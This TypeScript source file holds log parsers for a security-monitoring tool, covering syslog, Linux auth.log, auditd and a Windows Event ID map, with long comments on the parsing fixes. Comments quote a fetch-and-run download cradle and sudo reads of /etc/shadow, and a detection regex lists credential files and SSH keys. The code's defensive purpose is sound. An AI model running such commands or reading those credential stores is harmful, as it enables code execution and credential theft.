  // framing for parseAuthLog's regex to anchor on — it returns raw, which the
  // dispatch branch rejects. RFC 5424 is what rsyslog emits under
  // RSYSLOG_SyslogProtocol23Format and what syslog-ng's syslog() driver emits,
  // i.e. the standard for TLS/relay forwarding, so on those hosts every SSH
  // brute force, every successful root login and every sudo landed as
  // category "syslog" with user and action NULL — a failed root login was
  // field-identical to a successful publickey login. Reconstruct the 3164
  // shape parseAuthLog anchors on and keep the auth fields.
  if (app && AUTH_PROGRAM_RE.test(app)) {
    const d = tsValid ? parsedTs : new Date();
    const stamp = `${_MONTH_ABBR[d.getUTCMonth()]} ${String(d.getUTCDate()).padStart(2, " ")} `
      + `${String(d.getUTCHours()).padStart(2, "0")}:${String(d.getUTCMinutes()).padStart(2, "0")}:`
      + `${String(d.getUTCSeconds()).padStart(2, "0")}`;
    const pid = m[6] !== "-" ? `[${m[6]}]` : "";
    const auth = parseAuthLog(`${stamp} ${host || "-"} ${app}${pid}: ${m[8] || ""}`);
    if (auth) {
      return {
        ...auth,
        // The 5424 timestamp is full-precision and zone-qualified; the
        // reconstructed year-less stamp above exists only to satisfy the
        // regex, so never let it become the event time.
        timestamp: tsValid ? parsedTs : new Date(),
        source: app || host || "syslog",
        hostname: host,
        application: app,
        rawLine: line,
        parserUsed: "syslog5424_auth",
      };
    }
  }

  return {
    timestamp: tsValid ? parsedTs : new Date(),
    source: app || host || "syslog",
    level,
    category: "syslog",
    message: m[8] || "",
    hostname: host,
    application: app,
    sourceIp: safeIp(extractIPs(m[8] || "")[0]),
    rawLine: line,
    parserUsed: "syslog5424",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 4. Syslog RFC 3164
//    <PRI>Mon DD HH:MM:SS HOSTNAME TAG: MSG
// ══════════════════════════════════════════════════════════════════════════════

export function parseSyslog3164(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  // Try strict app:msg form first; fall back to "no app token" form
  // (some appliances emit '<134>Jun 02 22:00:00 host arbitrary text...'
  // with no 'app:' separator). Without the fallback that input fell
  // through to raw with the full '<PRI>date host …' kept in the message
  // — losing the syslog framing entirely.
  let m = line.match(/^<(\d{1,3})>(\w{3}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2})\s+(\S+)\s+(\S+?)(?:\[(\d+)\])?:\s*(.*)/);
  let hasApp = true;
  if (!m) {
    const m2 = line.match(/^<(\d{1,3})>(\w{3}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2})\s+(\S+)\s+(.*)/);
    if (!m2) return null;
    // Reshape into the same capture-group layout: [_, pri, ts, host, app, pid, msg]
    m = [m2[0], m2[1], m2[2], m2[3], "", undefined as any, m2[4]] as any;
    hasApp = false;
  }
  // PRI must be 0..191 per RFC; out-of-range = malformed. Reject so the
  // dispatcher can try other format detectors instead of stamping garbage.
  const priNum = parseInt(m![1]);
  if (priNum < 0 || priNum > 191) return null;

  const { level } = parseSeverityFromPRI(priNum);

  // BSD syslog allows omitting the host token entirely — the tag arrives
  // right after the timestamp ('<13>Jun  2 22:00:00 myapp[1234]: msg').
  // In that case the fallback above captures `myapp[1234]:` as the host,
  // which is wrong on two counts: it's the appname, and the trailing
  // colon doesn't belong. Detect + repair.
  let host = m![3];
  let app: string | undefined = hasApp ? m![4] : undefined;
  const hostTagM = host.match(/^([\w.-]+)(?:\[(\d+)\])?:?$/);
  if (!hasApp && hostTagM && host.endsWith(":")) {
    app = hostTagM[1];
    host = "";
  }
  // And strip any stray trailing colon that snuck through.
  host = host.replace(/:+$/, "");

  // F-006: a PRI-prefixed auth line (`<34>Jul 21 14:30:00 host sshd[777]: Failed
  // password for invalid user root from 203.0.113.77`) used to be stamped as generic
  // category:"syslog" with user/action NULL — parseAuthLog's regex doesn't match the
  // `<PRI>` prefix, so it never ran, and brute-force rules / user pivots / auth
  // dashboards lost structured context. When the program tag is an auth daemon,
  // reconstruct the de-PRI'd RFC3164 line and dispatch it to the auth normalizer,
  // then keep the auth fields (user/action/category/port) while preserving the
  // syslog framing (source/host/rawLine).
  if (app && AUTH_PROGRAM_RE.test(app)) {
    const pid = m![5] ? `[${m![5]}]` : "";
    const auth = parseAuthLog(`${m![2]} ${host || "-"} ${app}${pid}: ${m![6] || ""}`);
    if (auth) {
      return {
        ...auth,
        source: app || host,
        hostname: host || undefined,
        application: app,
        rawLine: line,
        parserUsed: "syslog3164_auth",
      };
    }
  }

  return {
    timestamp: _parseRfc3164Utc(m![2]) ?? new Date(),
    source: app || host,
    level,
    category: "syslog",
    message: m![6] || "",
    hostname: host || undefined,
    application: app,
    sourceIp: safeIp(extractIPs(m![6] || "")[0]),
    rawLine: line,
    parserUsed: "syslog3164",
  };
}

// Auth daemons whose PRI-prefixed syslog lines carry sshd/sudo/pam-style user +
// outcome that parseAuthLog can normalize (see F-006 in parseSyslog3164).
export const AUTH_PROGRAM_RE = /^(sshd|sudo|su|login|passwd|useradd|userdel|usermod|groupadd|chpasswd|pam[_-]?\w*|systemd-logind|polkitd|gdm|xdm|lightdm|sddm|cron|crond|dovecot|vsftpd|proftpd)$/i;

// ══════════════════════════════════════════════════════════════════════════════
// 5. Linux auth.log / secure
// ══════════════════════════════════════════════════════════════════════════════

export function parseAuthLog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  const m = line.match(/^(\w{3}\s+\d{1,2}\s+\d{2}:\d{2}:\d{2})\s+(\S+)\s+(\S+?)(?:\[\d+\])?:\s+(.*)$/);
  if (!m) return null;

  // The shape above is EVERY RFC-3164 line, so with nothing else this function
  // claimed every one of them. Measured over the corpus by calling it directly:
  // it accepts 157 records that belong to another vendor, carrying 93 distinct
  // program tags — kernel, postfix/smtpd, slapd, RT_FLOW, named, filterlog,
  // haproxy, radiusd, dhcpd, CheckPoint — against the 15 it legitimately wins,
  // whose tags are exactly sshd, sudo, CRON and systemd. Only dispatch order
  // stood between a Juniper flow record and being filed as a Linux logon.
  //
  // auth.log's identity is not a vendor, which is why this looked untestable —
  // it is the SET OF DAEMONS that write to it, and this file already declares
  // that set. AUTH_PROGRAM_RE sits directly above, written for this exact
  // question on behalf of parseSyslog3164 (F-006), and this function never
  // consulted it.
  //
  // `systemd` is not on that list and cannot simply be added: it is the tag on
  // every service-lifecycle message on the host, so it needs the body test the
  // dedicated auth daemons do not. Session vocabulary is what makes a systemd
  // line an auth record ("Started Session 42 of user root", "New session c3 of
  // user jsmith"); "nginx.service: Deactivated successfully" is not one.
  const program = m[3];
  const isAuthProgram = AUTH_PROGRAM_RE.test(program)
    || (/^systemd$/i.test(program) && /\bsession\b/i.test(m[4]));
  if (!isAuthProgram) return null;

  const body = m[4];
  // Match "fail" (not "failed"): PAM's ubiquitous "authentication failure" wording
  // (sshd/sudo) contains "failure", which /failed/ missed — so a failed privilege
  // escalation was logged at level "info" while the same line was classified
  // action:"login_failed" below.
  // `incorrect`, and the rest of the SUDO FAILURE VOCABULARY, were missing — and
  // a failed sudo is the canonical Linux privilege-escalation-failure line.
  // `bob : 3 incorrect password attempts ; … ; COMMAND=/bin/cat /etc/shadow`
  // contains none of fail/invalid/error/denied, so it was graded `level: info`
  // and reached `event.outcome` with nothing: an attempt to read the shadow
  // file, recorded as routine.
  //
  // The vocabulary is not invented here. The shipped rule library already
  // enumerates it — pack14's sudo-abuse rule lists `user NOT in sudoers`,
  // `is not allowed to execute`, `command not allowed`, `N incorrect password
  // attempts`, `pam_unix(sudo:auth) … authentication failure`, `a password is
  // required`, `no tty present` and the doas forms — so this reads the
  // detection content's own list rather than guessing one.
  const isSudoFailure = _SUDO_FAILURE.test(body);
  const isFailed = isSudoFailure || /fail|invalid|error|denied/i.test(body);
  // Pick a username with priority: sshd "for invalid user X from", sshd
  // "for X from", sudo "username : TTY=", systemd "Session N of user X",
  // PAM "for user X by Y" (PAM's su:session), and finally a /user|for X/
  // catch-all. Strip trailing punctuation and collapse "." that systemd
  // lines end with.
  const sshdInvalidUser = body.match(/\bfor\s+invalid\s+user\s+(\S+?)\s+from\b/i)?.[1];
  const sshdUser        = body.match(/\bfor\s+(\S+?)\s+from\b/i)?.[1];
  // 'Accepted certificate signed by CA from alice from 1.2.3.4'
  // 'User alice from 1.2.3.4 not allowed...'
  const sshdCertUser    = body.match(/\bfrom\s+([A-Za-z_][\w.@-]*)\s+from\b/i)?.[1];
  const sshdBannerUser  = body.match(/^User\s+([A-Za-z_][\w.@-]*)\s+from\b/i)?.[1];
  // sudo lines start 'username : TTY=pts/0 ; PWD=/...' — require the
  // 'TTY=' literal (or 'COMMAND=') so PAM-style 'pam_tally2(sshd:auth):
  // user admin' doesn't mistakenly capture the PAM module name.
  const sudoUser        = body.match(/^([\w._\-]+)\s*:\s*TTY=/i)?.[1]
                        ?? body.match(/^([\w._\-]+)\s*:\s*[^:]*\bCOMMAND=/i)?.[1];
  const sessionUser     = body.match(/\bSession\s+\d+\s+of\s+user\s+(\S+)/i)?.[1];
  // PAM "session opened for user root by admin(uid=1000)" — pick root,
  // not the literal word "user" that the looser fallback would grab.
  const pamUser         = body.match(/\bfor\s+user\s+(\S+?)(?:\s+by\b|\s*$)/i)?.[1];
  // openssh PAM auth failure "user=admin" key=value form
  const kvUser          = body.match(/\buser=([^\s,;]+)/i)?.[1];
  // Generic "user Y" / "for Y" with a stop on "from"/"by" to avoid
  // grabbing the next word like "user" from "for user X". Final fallback
  // takes the next whitespace-bounded token so 'user admin (1000)' still
  // captures 'admin'.
  const genericUser     = body.match(/\buser\s+(\S+?)(?:\s+from\b|\s+by\b|\s*$|[,;])/i)?.[1]
                        ?? body.match(/\bfor\s+(\S+?)(?:\s+from\b|\s+by\b|\s*$)/i)?.[1]
                        // …and this last fallback fires on ANY syslog body containing the
                        // word "user" followed by a word, which in ordinary English prose is
                        // constantly true. The stop-list lives in common.ts and is shared
                        // with parseLogLine's post-parse enrichment, which harvests the same
                        // shape — two divergent copies meant a word stopped in one still
                        // slipped through the other.
                        ?? (() => {
                          const c = body.match(/\buser\s+([A-Za-z_][\w.@-]*)/i)?.[1];
                          return c && !USER_PROSE_STOPWORDS.test(c) ? c : undefined;
                        })();
  // 'su: (to root) alice on pts/0' — the "(to X)" form is su's signature
  // for a successful invocation. The user is the second token after.
  const suUser          = body.match(/^\(to\s+\S+\)\s+(\S+)\s+on\b/i)?.[1];
  // cron job lines: 'CRON[123]: (root) CMD (/path/to/job)' — the account
  // the job ran as is the parenthesized token before CMD.
  const cronUser        = body.match(/^\((\S+)\)\s+CMD\b/)?.[1];
  // shadow-utils account changes: `new user: name=X, UID=0, …`,
  // `delete user 'X'`, `add 'X' to group 'sudo'`, and PAM's
  // `password changed for X`. The account named is the one that was changed.
  const acctNew = body.match(/^new user: name=([^\s,]+)/)?.[1];
  const acctDel = body.match(/^delete user '([^']+)'/)?.[1];
  const acctGrp = body.match(/^add '([^']+)' to (?:shadow )?group '([^']+)'/);
  const acctPw = body.match(/\bpassword changed for (\S+)/)?.[1];
  const acctUser = acctNew || acctDel || acctGrp?.[1] || acctPw;
  const rawUser = acctUser || sshdInvalidUser || sshdUser || sshdCertUser || sshdBannerUser || sudoUser || sessionUser || pamUser || kvUser || suUser || cronUser || genericUser;
  const user = rawUser?.replace(/[.,;:]+$/, "");

  // sudo lines also surface COMMAND=... — promote it to action so the
  // analyst sees the privileged command, not just "authentication".
  const sudoCmd = body.match(/\bCOMMAND=(.+?)(?:$|\s+;)/)?.[1];

  // sudo's `USER=` is the account being escalated TO, and su's "(to X)" the
  // same. `user` correctly holds the INVOKER, so the target reached no field at
  // all: "jsmith ran systemctl as root" and "jsmith ran systemctl as jsmith"
  // were field-for-field identical apart from free text, and privilege
  // escalation is the entire content of a sudo record. The CyberArk parser in
  // this repo already files the privileged account it names as `targetUser`.
  const escalationTarget = body.match(/\bUSER=(\S+)/)?.[1]?.replace(/[.,;:]+$/, "")
    ?? body.match(/^\(to\s+(\S+)\)/i)?.[1];

  // Classify the action so ExQL queries like `action=login_failed user=root`
  // hit a structured field instead of relying on full-text scan of message.
  // Order matters: sudo command takes priority (already a security event of
  // its own); then session boundaries; then login outcome.
  let action: string | undefined;
  if (acctUser) {
    action = acctNew ? "user_created" : acctDel ? "user_deleted" : acctGrp ? "group_member_added" : "password_changed";
  } else if (sudoCmd) {
    action = `sudo: ${sudoCmd.substring(0, 200)}`;
  } else if (/\bAccepted\s+(?:password|publickey|keyboard-interactive|certificate|none)\b/i.test(body)) {
    action = "login_success";
  } else if (/\bFailed\s+(?:password|publickey|keyboard-interactive|none)\b/i.test(body)
          || /\bauthentication\s+failure\b/i.test(body)
          || /\binvalid\s+user\b/i.test(body)
          || /\baccount\s+locked\b/i.test(body)
          || /\baccess\s+denied\b/i.test(body)) {
    action = "login_failed";
  } else if (/\bsession\s+opened\b/i.test(body)) {
    action = "session_opened";
  } else if (/\bsession\s+closed\b/i.test(body)) {
    action = "session_closed";
  } else if (/\bdisconnected|\bconnection\s+closed\b/i.test(body)) {
    // Dovecot reports a failed login as the disconnect that ended it.
    action = /\(auth failed\b/i.test(body) ? "login_failed" : "disconnect";
  }

  return {
    timestamp: _parseRfc3164Utc(m[1]) ?? new Date(),
    source: m[2],
    // A second account with UID 0, or a new member of an administrative
    // group, is how a foothold is kept on a Linux host.
    level: isFailed || (acctNew && /\bUID=0\b/.test(body)) || (acctGrp && /^(?:sudo|wheel|root|adm|admin)$/.test(acctGrp[2])) ? "warn" : "info",
    category: acctUser ? "account_management" : "authentication",
    message: body,
    sourceIp: safeIp(extractIPs(body)[0]),
    // sshd reports the client's source port as 'from <ip> port NNNNN'.
    port: safePort(body.match(/\bport\s+(\d{1,5})\b/i)?.[1]),
    user: safeUser(user),
    hostname: m[2],
    application: m[3],
    action,
    fields: {
      ...(escalationTarget ? { targetUser: escalationTarget.slice(0, 64) } : {}),
      ...(sudoCmd ? { commandLine: sudoCmd.slice(0, 500) } : {}),
      ...(acctGrp ? { group: acctGrp[2].slice(0, 64) } : {}),
      ...(acctNew && body.match(/\bUID=(\d+)/) ? { uid: Number(body.match(/\bUID=(\d+)/)![1]) } : {}),
      // A sudo line's `action` is the COMMAND (`sudo: /bin/cat /etc/shadow`),
      // which is what that branch is for — so the failure branches below it
      // never run and `_deriveOutcome`, which reads the action, has nothing to
      // work with. The outcome is stated here instead, and only for the sudo
      // failure vocabulary: a `session_closed` line that happens to contain the
      // word "error" is not an authentication failure.
      ...(isSudoFailure ? { outcome: "failure" } : {}),
    },
    rawLine: line,
    parserUsed: "authlog",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 6. Linux auditd
//    type=SYSCALL msg=audit(1679900000.123:456): arch=... syscall=... ...
// ══════════════════════════════════════════════════════════════════════════════

// auditd hex-encodes any EXECVE argument or PROCTITLE that contains a space,
// quote or NUL — which is precisely the shape an attacker's command line has.
// Decoding it is what turns `a1=2D6C61` back into `-la`.
export function _auditHexDecode(v: string): string | undefined {
  // Length/parity checked arithmetically rather than as `(?:[0-9A-Fa-f]{2}){2,}`:
  // a nested quantifier is the shape the ReDoS scanner flags, and this runs on
  // every auditd field on the ingest hot path.
  if (v.length < 4 || v.length % 2 !== 0 || !/^[0-9A-Fa-f]+$/.test(v)) return undefined;
  let out = "";
  for (let i = 0; i < v.length; i += 2) {
    const c = parseInt(v.slice(i, i + 2), 16);
    // NUL separates PROCTITLE arguments; anything below space that isn't a
    // separator means this was a number, not hex-encoded text.
    if (c === 0) { out += " "; continue; }
    if (c < 0x20 || c > 0x7e) return undefined;
    out += String.fromCharCode(c);
  }
  return out;
}

export function parseAuditd(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  const typeMatch = line.match(/type=(\S+)/);
  const auditMatch = line.match(/msg=audit\((\d+\.\d+):\d+\)/);
  if (!typeMatch) return null;
  // `type=` alone is not an auditd record. An AWS Macie syslog line reads
  // `type=SensitiveData:S3Object/CredentialsData …`, and 65 corpus records
  // belonging to other vendors were claimed here against 4 of its own. The
  // kernel audit marker `msg=audit(<epoch>.<ms>:<serial>)` is what identifies
  // one, and it was already being matched two lines up and then never
  // required. `node=`-prefixed audispd forwarding still carries it, and the
  // explicit token covers renderings that drop the marker.
  if (!auditMatch && !/\bauditd?\b|\baudispd\b/i.test(line)) return null;
  // Native /var/log/audit/audit.log AVC records start `type=AVC msg=audit(`, so
  // this parser — dispatch step 10 — claimed 100% of them and parseSELinuxAVC,
  // step 230, was structurally unreachable for the primary SELinux source. An
  // AVC record has no op=, and isExec is false, so action came out undefined:
  // `action=deny` rules never matched an SELinux denial, a granted AVC was
  // stamped "warn" identically to a denial, and comm= plus the scontext/tcontext
  // pair — the two fields every AVC rule keys on — were dropped. The `node=`
  // prefixed variant (remote audispd forwarding) escaped this gate and reached
  // the right parser, so the same event normalized two incompatible ways
  // depending only on transport. Decline it here; the specialist handles it.
  if (/^AVC$/i.test(typeMatch[1]) && /avc:\s+(?:denied|granted)/i.test(line)) return null;

  const fields: Record<string, string> = {};
  const kvRe = /(\w+)=(?:"([^"]*)"|(\S+))/g;
  let kv;
  while ((kv = kvRe.exec(line)) !== null) {
    fields[kv[1]] = kv[2] || kv[3];
  }

  const auditType = typeMatch[1];
  const isAuth = /USER_AUTH|USER_LOGIN|USER_ACCT|CRED_ACQ|USER_ERR/.test(auditType);
  const isExec = /EXECVE|SYSCALL|PROCTITLE/.test(auditType);

  // The operation lives in op= inside the quoted msg='...' blob (which the
  // generic kv pass swallows as part of the msg value), with the outcome in
  // res=; syscall/exec records convey the action via the executable.
  const op = line.match(/\bop=([^\s']+)/)?.[1];
  const res = fields.res?.replace(/'+$/, "");

  // EXECVE is the record that carries the argv, and it was parsed into the local
  // `fields` map and then emitted in NO structured field at all — the executed
  // command line is the single highest-value field in Linux process telemetry.
  // Worse, the post-parse extractor's user-agent fallback matches any trailing
  // quoted token containing curl/wget/python, so a download cradle
  // (`curl -s http://…/x.sh | bash`) was filed into fields.userAgent: the
  // command-line rules found nothing AND the UA baselines were poisoned with
  // shell commands. Reconstruct argv in index order, decoding auditd's hex form.
  const argvParts: string[] = [];
  let argvDecoded = false; // an argument arrived hex-encoded: the line as written hides it from every message rule
  {
    const argRe = /\ba(\d{1,3})=(?:"([^"]*)"|(\S+))/g;
    let am: RegExpExecArray | null;
    while ((am = argRe.exec(line)) !== null) {
      const idx = parseInt(am[1], 10);
      const dec = am[2] === undefined ? _auditHexDecode(am[3]) : undefined;
      if (dec !== undefined) argvDecoded = true;
      const val = am[2] !== undefined ? am[2] : (dec ?? am[3]);
      argvParts[idx] = val;
    }
  }
  const argv = argvParts.filter((v) => v !== undefined);
  // PROCTITLE carries the whole cmdline hex-encoded with NUL separators.
  const proctitle = fields.proctitle ? _auditHexDecode(fields.proctitle) : undefined;
  const commandLine = (argv.length ? argv.join(" ") : proctitle?.trim()) || undefined;
  const processName = argv[0] ?? fields.exe ?? proctitle?.trim().split(/\s+/)[0];

  const action = op
    ? (res ? `${op}:${res}` : op)
    : isExec && fields.exe ? `exec:${fields.exe}`
    : isExec && processName ? `exec:${processName}` : undefined;
  // NOTE: auditSuccess is computed below and folded into level/message; the action
  // string keeps the op:res shape callers already match on.

  // auditd emits addr=? and hostname=? for every LOCAL (non-network) event — nearly all
  // sudo/cron/local-login/PAM records. The generic KV pass captures the literal "?" (truthy),
  // so it used to land in sourceIp/hostname, polluting IP-based correlation/enrichment/threat
  // lookups with a bogus "?" address. Treat "?" (and empty) as absent.
  const auditAddr = fields.addr && fields.addr !== "?" ? fields.addr : undefined;
  const auditHost = fields.hostname && fields.hostname !== "?" ? fields.hostname : undefined;
  // The peer as a NAME. `auditHost` doubles as an address on most records and
  // safeIp already takes that path into sourceIp, so only keep it here when it
  // is not one — otherwise the same value would sit in two columns again.
  const auditPeerName = auditHost && !/^\d{1,3}(?:\.\d{1,3}){3}$/.test(auditHost)
    && !/^[0-9a-f:]+$/i.test(auditHost) ? auditHost : undefined;

  // SYSCALL records state their outcome in success=yes|no, and it was never read:
  // a DENIED syscall was byte-identical to a permitted one, so an EPERM on a
  // sensitive path — the reason the audit rule exists — was indistinguishable from
  // routine activity. res=failed/success carries the same verdict on PAM records.
  const auditSuccess = fields.success ?? (typeof res === "string" && /^(?:success|failed)$/i.test(res) ? res : undefined);
  const auditFailed = typeof auditSuccess === "string"
    && /^(?:no|failed)$/i.test(auditSuccess.trim());
  // The audit RULE key (`key="exec-watch"`) names which rule fired. Dropping it
  // means an operator cannot tell which of their audit rules produced the record.
  const auditKey = fields.key && fields.key !== "(null)" ? fields.key.replace(/^"|"$/g, "") : undefined;
  // auditd writes uid=4294967295 (0xFFFFFFFF) for UNSET — a sentinel, not a user —
  // and a bare numeric uid is not an identity either. Prefer the account name;
  // fall back to a numeric uid only in the uid=NNN form so it is never mistaken
  // for a username, and never emit the sentinel.
  // A PATH record names the file the audit rule fired on — and that name was
  // reaching no column at all. `type=PATH … name="/etc/shadow"` came out as a
  // level=info line with an empty `fields`, so the record whose entire purpose
  // is "someone touched the password database" was indistinguishable from any
  // other audit chatter, and no rule or search could reach the path.
  const auditPath = /\btype=PATH\b/.test(line)
    ? line.match(/\bname="([^"]{1,400})"/)?.[1] ?? line.match(/\bname=([^\s"]{1,400})/)?.[1]
    : undefined;
  // The paths whose reading IS the finding. Deliberately a short, explicit list
  // of credential and trust stores — not an inference from free text.
  const SENSITIVE_PATH =
    /^\/etc\/(?:shadow|gshadow|sudoers(?:\.d\/|$)|ssh\/ssh_host_\w+_key|krb5\.keytab|pam\.d\/)|^\/root\/\.ssh\/|\/\.aws\/credentials$|\/\.ssh\/id_(?:rsa|ecdsa|ed25519)$/;
  const sensitivePath = auditPath !== undefined && SENSITIVE_PATH.test(auditPath);
  const UNSET = "4294967295";
  const auditUser = fields.acct && fields.acct !== "?" ? fields.acct
    : [fields.auid, fields.uid].find((v) => v && v !== UNSET && v !== "?")
      ? `uid=${[fields.auid, fields.uid].find((v) => v && v !== UNSET && v !== "?")}`
      : undefined;
  return {
    timestamp: auditMatch ? vendorTime(parseFloat(auditMatch[1]) * 1000) : new Date(),
    source: "auditd",
    level: /USER_ERR|ANOM|AVC|SELINUX_ERR/.test(auditType) ? "warn"
      : auditFailed ? "warn"
      : sensitivePath ? "warn" : "info",
    category: isAuth ? "authentication" : isExec ? "process" : "audit",
    message: [line,
              (argvDecoded || (proctitle && !argv.length)) && commandLine ? `cmd=${commandLine.slice(0, 500)}` : "",
              auditFailed ? "[DENIED]" : "",
              auditKey ? `key=${auditKey}` : ""].filter(Boolean).join(" "),
    user: safeUser(auditUser),
    sourceIp: safeIp(auditAddr || auditHost),
    // NOT `hostname: auditHost`. On the PAM and network record types — which is
    // where auditd populates this at all — `hostname=` is the REMOTE PEER, the
    // same party as `addr=`, and it was already going to sourceIp one line up.
    // Putting it here made the asset column name whoever connected: a failed SSH
    // authentication came back with hostname `attacker-box.evil.io`, and because
    // the column was non-empty the post-parse fill could not replace it with the
    // server from the syslog header — so the machine actually being attacked was
    // discarded on every relayed record. Leaving it unset lets that fill supply
    // the real asset; the peer keeps its own field below.
    action,
    // Populating `fields` here also stops the post-parse extractor from running
    // on this line at all, which is what filed the command line as a user agent.
    fields: (commandLine || processName || auditKey || auditPath || auditPeerName) ? {
      ...(commandLine ? { commandLine: commandLine.slice(0, 500) } : {}),
      ...(processName ? { processName: processName.slice(0, 300) } : {}),
      ...(auditKey ? { auditRuleKey: auditKey } : {}),
      ...(auditPath ? { targetObject: auditPath.slice(0, 400) } : {}),
      ...(auditPath ? { filePath: auditPath.slice(0, 400) } : {}),
      // The peer, kept only when it is a NAME — an address is already sourceIp.
      ...(auditPeerName ? { sourceHostname: auditPeerName.slice(0, 253) } : {}),
      ...(auditSuccess ? { outcome: auditFailed ? "failure" : "success" } : {}),
    } : undefined,
    rawLine: line,
    parserUsed: "auditd",
  };
}

// ══════════════════════════════════════════════════════════════════════════════
// 7. Windows Event Log (text + XML export with EventID mapping)
// ══════════════════════════════════════════════════════════════════════════════

export const WIN_EVENT_MAP: Record<string, { level: "error" | "warn" | "info"; category: string; desc: string }> = {
  // ── Non-Audit / Event Log ────────────────────────────────────────────────
  "1100": { level: "warn",  category: "system",            desc: "Event logging service shut down" },
  "1102": { level: "error", category: "defense_evasion",   desc: "Audit log was cleared" },
  // 1074 is the record behind `System Shutdown Initiated Remotely`, and it had
  // no entry here — so a real shutdown composed as `[EventID 1074] Windows
  // Event 1074`, which names neither the machine, the account, nor the fact
  // that anything was shut down. The rule matched through the widened raw line
  // and an analyst opening the alert learned nothing from the message.
  "1074": { level: "warn",  category: "system",            desc: "System shutdown or restart initiated" },
  // ── PowerShell (Microsoft-Windows-PowerShell/Operational) ────────────────
  // Script-block logging is among the highest-value Windows telemetry there is:
  // 4104 carries the DEOBFUSCATED script body. These IDs were absent from the map
  // entirely, so every PowerShell event arrived as a flat info-level
  // "Windows Event 4104" with the script text discarded.
  "600":  { level: "info",  category: "endpoint",          desc: "PowerShell provider lifecycle" },
  "4103": { level: "info",  category: "endpoint",          desc: "PowerShell module/pipeline execution" },
  "4104": { level: "warn",  category: "endpoint",          desc: "PowerShell script block logging" },
  "4105": { level: "info",  category: "endpoint",          desc: "PowerShell script start" },
  "4106": { level: "info",  category: "endpoint",          desc: "PowerShell script stop" },
  // ── Directory Service / SAM object access ────────────────────────────────
  // 4662 carries the Properties GUID; 1131f6aa-…/1131f6ad-…/89e95b76-… are the
  // DS-Replication-Get-Changes rights — the canonical DCSync signal.
  "4661": { level: "warn",  category: "credential_access", desc: "Handle to an object was requested (SAM/DS)" },
  "4662": { level: "warn",  category: "credential_access", desc: "Operation performed on an Active Directory object" },
  // ── Microsoft Defender Antivirus (Windows Defender/Operational) ──────────
  "1116": { level: "error", category: "endpoint",          desc: "Defender detected malware" },
  "1117": { level: "warn",  category: "endpoint",          desc: "Defender took action on malware" },
  "1118": { level: "warn",  category: "endpoint",          desc: "Defender action on malware failed" },
  "1119": { level: "error", category: "endpoint",          desc: "Defender critically failed to act on malware" },
  // ── System / Security State ──────────────────────────────────────────────
  "4608": { level: "info",  category: "system",            desc: "Windows is starting up" },
  "4609": { level: "info",  category: "system",            desc: "Windows is shutting down" },
  "4610": { level: "info",  category: "system",            desc: "Authentication package loaded by LSA" },
  "4611": { level: "info",  category: "system",            desc: "Trusted logon process registered with LSA" },
  "4612": { level: "warn",  category: "system",            desc: "Audit message queue exhausted — audits lost" },
  "4614": { level: "info",  category: "system",            desc: "Notification package loaded by SAM" },
  "4615": { level: "warn",  category: "system",            desc: "Invalid use of LPC port" },
  "4616": { level: "warn",  category: "system",            desc: "System time was changed" },
  "4618": { level: "warn",  category: "system",            desc: "Monitored security event pattern occurred" },
  "4621": { level: "warn",  category: "system",            desc: "Admin recovered system from CrashOnAuditFail" },
  "4622": { level: "info",  category: "system",            desc: "Security package loaded by LSA" },
  // ── Logon / Logoff ───────────────────────────────────────────────────────
  "4624": { level: "info",  category: "authentication",    desc: "Account successfully logged on" },
  "4625": { level: "warn",  category: "authentication",    desc: "Account failed to log on" },
  "4626": { level: "info",  category: "authentication",    desc: "User/Device claims information" },
  "4627": { level: "info",  category: "authentication",    desc: "Group membership information" },
  "4634": { level: "info",  category: "authentication",    desc: "Account was logged off" },
  "4647": { level: "info",  category: "authentication",    desc: "User initiated logoff" },
  "4648": { level: "warn",  category: "credential_access", desc: "Logon attempted using explicit credentials" },
  "4649": { level: "error", category: "authentication",    desc: "Replay attack was detected" },
  "4675": { level: "info",  category: "authentication",    desc: "SIDs were filtered" },
  "4778": { level: "info",  category: "authentication",    desc: "Session reconnected to Window Station" },
  "4779": { level: "info",  category: "authentication",    desc: "Session disconnected from Window Station" },
  "4800": { level: "info",  category: "authentication",    desc: "Workstation was locked" },
  "4801": { level: "info",  category: "authentication",    desc: "Workstation was unlocked" },
  "4802": { level: "info",  category: "authentication",    desc: "Screen saver invoked" },
  "4803": { level: "info",  category: "authentication",    desc: "Screen saver dismissed" },
  "4964": { level: "warn",  category: "authentication",    desc: "Special groups assigned to new logon" },
  "5632": { level: "info",  category: "authentication",    desc: "Authentication to wireless network requested" },
  "5633": { level: "info",  category: "authentication",    desc: "Authentication to wired network requested" },
  "5378": { level: "warn",  category: "authentication",    desc: "Credentials delegation disallowed by policy" },
  // ── Object Access ────────────────────────────────────────────────────────
  "4656": { level: "info",  category: "object_access",     desc: "Handle to object requested" },
  "4657": { level: "warn",  category: "object_access",     desc: "Registry value modified" },
  "4658": { level: "info",  category: "object_access",     desc: "Handle to object closed" },
  "4659": { level: "warn",  category: "object_access",     desc: "Handle requested with intent to delete" },
  "4660": { level: "warn",  category: "object_access",     desc: "Object was deleted" },
  "4663": { level: "info",  category: "object_access",     desc: "Attempt to access an object" },
  "4671": { level: "warn",  category: "object_access",     desc: "Application accessed blocked ordinal via TBS" },
  "4691": { level: "info",  category: "object_access",     desc: "Indirect access to object requested" },
  "5140": { level: "info",  category: "file_access",       desc: "Network share object accessed" },
  "5142": { level: "warn",  category: "file_access",       desc: "Network share object added" },
  "5143": { level: "warn",  category: "file_access",       desc: "Network share object modified" },
  "5144": { level: "warn",  category: "file_access",       desc: "Network share object deleted" },
  "5145": { level: "info",  category: "file_access",       desc: "Network share access check" },
  "5146": { level: "warn",  category: "firewall",          desc: "WFP blocked a packet" },
  "5147": { level: "warn",  category: "firewall",          desc: "Restrictive WFP filter blocked a packet" },
  "5148": { level: "error", category: "firewall",          desc: "WFP detected DoS attack — defensive mode" },
  "5149": { level: "info",  category: "firewall",          desc: "DoS attack subsided — normal processing resumed" },
  "5168": { level: "warn",  category: "file_access",       desc: "SPN check for SMB/SMB2 failed" },
  "5888": { level: "info",  category: "system",            desc: "COM+ Catalog object modified" },
  "5889": { level: "warn",  category: "system",            desc: "COM+ Catalog object deleted" },
